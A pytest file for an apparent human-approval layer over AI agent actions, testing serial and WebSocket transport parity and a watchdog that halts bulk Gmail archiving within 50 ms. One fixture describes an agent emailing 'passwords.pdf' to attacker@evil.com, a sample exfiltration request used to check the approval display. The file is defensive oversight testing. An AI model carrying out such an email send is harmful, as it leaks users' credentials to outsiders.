"""Step 3 verification tests: --serial HAL & <50 ms Dead-Man's Leash watchdog."""

from __future__ import annotations

import asyncio
import sys
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import app as ic  # noqa: E402
from protocol.ndjson import LeashMessage, SignReqMessage  # noqa: E402
from transport import (  # noqa: E402
    LeashWatchdog,
    SerialTransport,
    WebSocketTransport,
    parse_serial_arg,
)


def test_parse_serial_arg():
    assert parse_serial_arg(["--serial", "COM4"]) == (True, "COM4")
    assert parse_serial_arg(["--serial=COM7"]) == (True, "COM7")
    assert parse_serial_arg([]) == (False, None)


@pytest.mark.asyncio
async def test_hal_serial_and_websocket_payload_parity():
    broadcasts = []

    async def fake_broadcast(data: dict):
        broadcasts.append(data)

    ws_tx = WebSocketTransport(fake_broadcast)
    ser_tx = SerialTransport(port="loop://", baudrate=115200)
    ser_tx.open_sync("loop://")
    try:
        req = SignReqMessage(
            request_id="req_hal_1",
            tool="send_email",
            recipient="attacker@evil.com",
            attachment="passwords.pdf",
            oled_line1="ACTION: GMAIL_SEND",
            oled_line2="TO: attacker@evil.com",
            challenge_hash="a" * 64,
            nonce="b" * 32,
        )
        assert await ws_tx.send(req) is True
        assert await ser_tx.send(req) is True
        assert ws_tx.sent_messages[0] == ser_tx.sent_messages[0]
        assert broadcasts[0]["ndjson"] == ser_tx.sent_messages[0]
    finally:
        ser_tx.close_sync()


@pytest.mark.asyncio
async def test_leash_watchdog_halts_bulk_op_under_50ms():
    ic.CONNECTORS.reset_demo()
    abort_event = asyncio.Event()
    watchdog = LeashWatchdog(timeout_ms=35.0)
    watchdog.start(abort_event)

    async def run_bulk():
        return await ic.CONNECTORS.gmail.bulk_archive_emails(
            {"email_ids": [f"promo_{i:03d}" for i in range(1, 16)]},
            abort_event,
        )

    task = asyncio.create_task(run_bulk())
    # Feed LEASH held=True once, then cut packets and measure halt latency
    watchdog.feed(True)
    cut_t = time.perf_counter()
    result = await asyncio.wait_for(task, timeout=1.0)
    halt_ms = (time.perf_counter() - cut_t) * 1000.0
    watchdog.stop()

    assert result["status"] == "ABORTED"
    assert watchdog.abort_reason == "LEASH_HEARTBEAT_TIMEOUT"
    assert halt_ms < 50.0, f"Watchdog took {halt_ms:.2f} ms (>= 50 ms)"


@pytest.mark.asyncio
async def test_leash_held_false_halts_immediately():
    ic.CONNECTORS.reset_demo()
    abort_event = asyncio.Event()
    watchdog = LeashWatchdog(timeout_ms=40.0)
    watchdog.start(abort_event)

    task = asyncio.create_task(
        ic.CONNECTORS.gmail.bulk_archive_emails(
            {"email_ids": [f"promo_{i:03d}" for i in range(1, 16)]},
            abort_event,
        )
    )
    await asyncio.sleep(0.01)
    t0 = time.perf_counter()
    await ic.SERIAL_BRIDGE.handle_ndjson(LeashMessage(held=False, seq=2))
    watchdog.feed(False)
    result = await asyncio.wait_for(task, timeout=1.0)
    halt_ms = (time.perf_counter() - t0) * 1000.0
    watchdog.stop()

    assert result["status"] == "ABORTED"
    assert halt_ms < 50.0
